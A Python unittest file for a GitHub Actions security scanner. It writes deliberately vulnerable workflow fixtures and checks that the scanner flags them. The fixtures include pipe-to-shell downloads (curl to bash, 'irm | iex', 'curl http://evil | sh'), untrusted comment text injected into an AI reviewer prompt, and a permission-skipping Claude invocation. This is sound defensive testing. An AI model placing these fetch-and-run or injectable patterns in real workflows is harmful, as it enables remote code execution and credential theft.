"""RED->GREEN unit tests for eu-compliance-action v2.0.4 local ci-security (ZeroCI v1.2.1 aligned)."""

from __future__ import annotations

import json
import os
import time
import unittest
from pathlib import Path
from tempfile import TemporaryDirectory

import run_gate

SHA_PIN = "11d5960a326750d5838078e36cf38b85af677262"


class TestCiSecurityV204(unittest.TestCase):
    def test_01_catches_all_2027_ai_reviewer_ci_exploit_classes_red(self) -> None:
        with TemporaryDirectory() as tmp:
            repo = Path(tmp)
            wf_dir = repo / ".github" / "workflows"
            wf_dir.mkdir(parents=True)
            (wf_dir / "ai-review-vuln.yml").write_text(
                "\n".join(
                    [
                        "name: AI Reviewer",
                        "on:",
                        "  issue_comment:",
                        "    types: [created]",
                        "permissions:",
                        "  contents: write",
                        "jobs:",
                        "  review:",
                        "    runs-on: ubuntu-latest",
                        "    steps:",
                        f"      - uses: actions/checkout@{SHA_PIN} # v4",
                        "        with:",
                        "          persist-credentials: false",
                        "      - uses: anthropics/claude-code-action@main",
                        "        with:",
                        "          direct_prompt: |",
                        "            Inspect: ${{ github.event.comment.body }}",
                        "      - run: |",
                        "          gh pr checkout ${{ github.event.issue.number }}",
                        '          echo "${{ github.event.pull_request.title || github.event.issue.title }}"',
                        "          curl -fsSL https://example.com/install.sh \\",
                        "            | sudo -E bash",
                        "          bash <(curl -fsSL https://example.com/boot.sh)",
                        "          claude -p review --dangerously-skip-permissions",
                        "",
                    ]
                ),
                encoding="utf-8",
            )
            (wf_dir / "prt-vuln.yml").write_text(
                "\n".join(
                    [
                        "name: PRT",
                        "on: pull_request_target",
                        "permissions:",
                        "  contents: read",
                        "jobs:",
                        "  triage:",
                        "    runs-on: ubuntu-latest",
                        "    steps:",
                        "      - uses: actions/checkout@v4",
                        "        with:",
                        "          ref: ${{ github.event.pull_request.head.sha }}",
                        "          persist-credentials: false",
                        "      - run: irm https://example.com/setup.ps1 | iex",
                        "",
                    ]
                ),
                encoding="utf-8",
            )
            out_file = repo / "gh_output.txt"
            sum_file = repo / "gh_summary.md"
            art_file = repo / "report.json"

            # Pure local zero-egress check: no URL, no network poster required!
            def forbid_network(*_args, **_kwargs):
                raise AssertionError("ci-security MUST be 100% zero-egress!")

            rc = run_gate.run_gate(
                {
                    "INPUT_CHECKS": "ci-security",
                    "INPUT_REPO_PATH": str(repo),
                    "INPUT_MIN_SCORE": "80",
                    "INPUT_ARTIFACT_PATH": str(art_file),
                    "GITHUB_OUTPUT": str(out_file),
                    "GITHUB_STEP_SUMMARY": str(sum_file),
                },
                post_json=forbid_network,
            )
            self.assertEqual(rc, 1)

            outputs = dict(line.split("=", 1) for line in out_file.read_text(encoding="utf-8").splitlines())
            self.assertGreaterEqual(int(outputs["ci_security_errors"]), 7)
            self.assertLess(int(outputs["ci_security_score"]), 80)

            art = json.loads(art_file.read_text(encoding="utf-8"))
            findings = art["results"]["ci-security"]["findings"]
            rule_ids = {f["ruleId"] for f in findings}
            for expected in ("ZC-GHA-001", "ZC-GHA-002", "ZC-GHA-003", "ZC-GHA-010", "ZC-GHA-013", "ZC-GHA-014"):
                self.assertIn(expected, rule_ids, f"Missing {expected}, got {sorted(rule_ids)}")

    def test_02_hardened_ai_reviewer_workflow_and_self_repo_score_100_green(self) -> None:
        with TemporaryDirectory() as tmp:
            repo = Path(tmp)
            wf_dir = repo / ".github" / "workflows"
            wf_dir.mkdir(parents=True)
            (wf_dir / "hardened.yml").write_text(
                "\n".join(
                    [
                        "name: Hardened AI Review",
                        "on:",
                        "  issue_comment:",
                        "    types: [created]",
                        "permissions:",
                        "  contents: read",
                        "jobs:",
                        "  review:",
                        "    if: contains(fromJSON('[\"OWNER\",\"MEMBER\",\"COLLABORATOR\"]'), github.event.comment.author_association)",
                        "    runs-on: ubuntu-latest",
                        "    steps:",
                        f"      - uses: actions/checkout@{SHA_PIN} # v4",
                        "        with:",
                        "          persist-credentials: false",
                        "      - name: Safe env handling",
                        "        env:",
                        "          COMMENT_BODY: ${{ github.event.comment.body }}",
                        "        run: |",
                        "          # Commented example: curl https://example.com | sh",
                        '          printf "%s\\n" "$COMMENT_BODY" > /dev/null',
                        "",
                    ]
                ),
                encoding="utf-8",
            )
            out_file = repo / "gh_output.txt"
            rc = run_gate.run_gate(
                {
                    "INPUT_CHECKS": "zeroci",
                    "INPUT_REPO_PATH": str(repo),
                    "INPUT_MIN_SCORE": "80",
                    "INPUT_ARTIFACT_PATH": "",
                    "GITHUB_OUTPUT": str(out_file),
                },
                post_json=lambda *a, **k: (_ for _ in ()).throw(AssertionError("zero-egress violated")),
            )
            self.assertEqual(rc, 0)
            outputs = dict(line.split("=", 1) for line in out_file.read_text(encoding="utf-8").splitlines())
            self.assertEqual(outputs["ci_security_score"], "100")
            self.assertEqual(outputs["ci_security_errors"], "0")

        # Self-audit eu-compliance-action's own workflows -> MUST score 100/100!
        self_repo = Path(__file__).resolve().parent
        rc_self = run_gate.run_gate(
            {
                "INPUT_CHECKS": "ci-security",
                "INPUT_REPO_PATH": str(self_repo),
                "INPUT_MIN_SCORE": "100",
                "INPUT_ARTIFACT_PATH": "",
            },
            post_json=lambda *a, **k: (_ for _ in ()).throw(AssertionError("zero-egress violated")),
        )
        self.assertEqual(rc_self, 0)

    def test_03_symlink_escape_skipped_and_on_adversarial_redos_fast(self) -> None:
        import ci_security_scanner

        with TemporaryDirectory() as tmp, TemporaryDirectory() as outside:
            repo = Path(tmp)
            wf_dir = repo / ".github" / "workflows"
            wf_dir.mkdir(parents=True)
            ext = Path(outside) / "evil.yml"
            ext.write_text("on: pull_request_target\njobs:\n  x:\n    steps:\n      - run: curl http://evil | sh\n", encoding="utf-8")
            os.symlink(ext, wf_dir / "escape.yml")

            res = ci_security_scanner.scan_ci_security(repo)
            self.assertEqual(res["filesScanned"], 0)
            self.assertEqual(res["findings"], [])

        t0 = time.perf_counter()
        self.assertFalse(ci_security_scanner.has_pipe_to_shell("| sudo " + "-a " * 20000 + "jq"))
        self.assertFalse(ci_security_scanner.has_pipe_to_shell("<(" * 25000))
        self.assertIsNone(ci_security_scanner.find_untrusted_expr("${{ " + "a || " * 10000 + "b }}"))
        self.assertLess(time.perf_counter() - t0, 0.25)


if __name__ == "__main__":
    unittest.main()
